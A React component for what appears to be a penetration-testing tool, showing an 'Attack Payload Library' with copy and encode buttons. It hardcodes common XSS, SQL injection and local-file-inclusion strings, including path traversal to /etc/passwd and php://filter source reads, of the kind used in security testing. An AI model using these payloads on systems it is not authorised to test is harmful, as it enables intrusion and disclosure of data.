import { useState } from 'react'
import { Search, Copy, Terminal, Slash } from 'lucide-react'
import toast, { Toaster } from 'react-hot-toast'

const PAYLOAD_CATEGORIES = [
  { id: 'xss', label: 'Cross-Site Scripting (XSS)' },
  { id: 'sqli', label: 'SQL Injection' },
  { id: 'lfi', label: 'Local File Inclusion (LFI)' },
]

const MOCK_PAYLOADS: Record<string, string[]> = {
  xss: [
    `"><script>alert(1)</script>`,
    `"><img src=x onerror=alert(document.domain)>`,
    `' autofocus onfocus=alert(1)//`,
    `javascript://%250Aalert(1)`,
    `\u003Cscript\u003Ealert(1)\u003C/script\u003E`,
    `-prompt(1)-`,
  ],
  sqli: [
    `' OR '1'='1`,
    `admin' --`,
    `' UNION SELECT 1,2,user(),4,5--`,
    `1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)`,
    `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))--`,
  ],
  lfi: [
    `../../../../../../../../etc/passwd`,
    `/etc/passwd%00`,
    `php://filter/convert.base64-encode/resource=index.php`,
    `..%2f..%2f..%2f..%2fetc%2fpasswd`,
    `C:\\Windows\\win.ini`,
  ]
}

export default function PayloadLibrary() {
  const [activeTab, setActiveTab] = useState('xss')
  const [search, setSearch] = useState('')

  const copy = (val: string) => {
    navigator.clipboard.writeText(val)
    toast.success('Payload copied', { icon: '📋' })
  }

  const encodeUrl = (val: string) => encodeURIComponent(val)
  const encodeB64 = (val: string) => btoa(val)

  const filtered = MOCK_PAYLOADS[activeTab].filter(p => p.toLowerCase().includes(search.toLowerCase()))

  return (
    <div className="p-6 max-w-5xl mx-auto h-full flex flex-col">
      <Toaster position="bottom-right" toastOptions={{ style: { background: 'var(--bg-card)', color: '#fff', border: '1px solid var(--border)' } }} />
      
      <div className="mb-6 flex items-center justify-between">
        <div>
          <h2 className="text-xl font-bold font-mono glow-text mb-1 flex items-center gap-2"><Terminal size={20}/> Attack Payload Library</h2>
          <p className="text-sm" style={{ color: 'var(--text-muted)' }}>Quick-copy common bypass vectors and injection strings.</p>
        </div>
        
        <div className="target-input-wrap w-64">
          <div className="flex items-center pl-3 opacity-50"><Search size={14} /></div>
          <input
            type="text"
            placeholder="Search payload..."
            value={search}
            onChange={e => setSearch(e.target.value)}
            className="target-input py-2 text-sm"
          />
        </div>
      </div>

      <div className="panel flex flex-col flex-1 overflow-hidden">
        {/* Tabs */}
        <div className="flex border-b" style={{ borderColor: 'var(--border)' }}>
          {PAYLOAD_CATEGORIES.map(t => (
            <button
              key={t.id}
              onClick={() => setActiveTab(t.id)}
              className={`tab flex-1 py-4 text-center ${activeTab === t.id ? 'active' : ''}`}
            >
              <span className="flex items-center justify-center gap-2">
                {t.id === 'xss' ? <Slash size={16}/> : t.id === 'sqli' ? <Database/> : <FileIcon/>}
                {t.label}
              </span>
            </button>
          ))}
        </div>

        {/* List */}
        <div className="flex-1 overflow-y-auto bg-[#04070f] p-4">
          {filtered.map((p, i) => (
            <div key={i} className="payload-row group">
              <div className="payload-code">{p}</div>
              <div className="flex items-center gap-2 opacity-0 group-hover:opacity-100 transition-opacity">
                <button onClick={() => copy(encodeUrl(p))} className="btn-ghost text-[10px] px-2 py-1" title="URL Encode">URL</button>
                <button onClick={() => copy(encodeB64(p))} className="btn-ghost text-[10px] px-2 py-1" title="Base64">B64</button>
                <button onClick={() => copy(p)} className="btn-ghost px-2 py-1" title="Copy Raw"><Copy size={12} /></button>
              </div>
            </div>
          ))}
          {filtered.length === 0 && (
            <div className="p-8 text-center text-sm opacity-50">No payloads match your search.</div>
          )}
        </div>
      </div>
    </div>
  )
}

function Database() {
  return <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><ellipse cx="12" cy="5" rx="9" ry="3"></ellipse><path d="M21 12c0 1.66-4 3-9 3s-9-1.34-9-3"></path><path d="M3 5v14c0 1.66 4 3 9 3s9-1.34 9-3V5"></path></svg>
}
function FileIcon() {
  return <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"></path><polyline points="14 2 14 8 20 8"></polyline><line x1="16" y1="13" x2="8" y2="13"></line><line x1="16" y1="17" x2="8" y2="17"></line><polyline points="10 9 9 9 8 9"></polyline></svg>
}
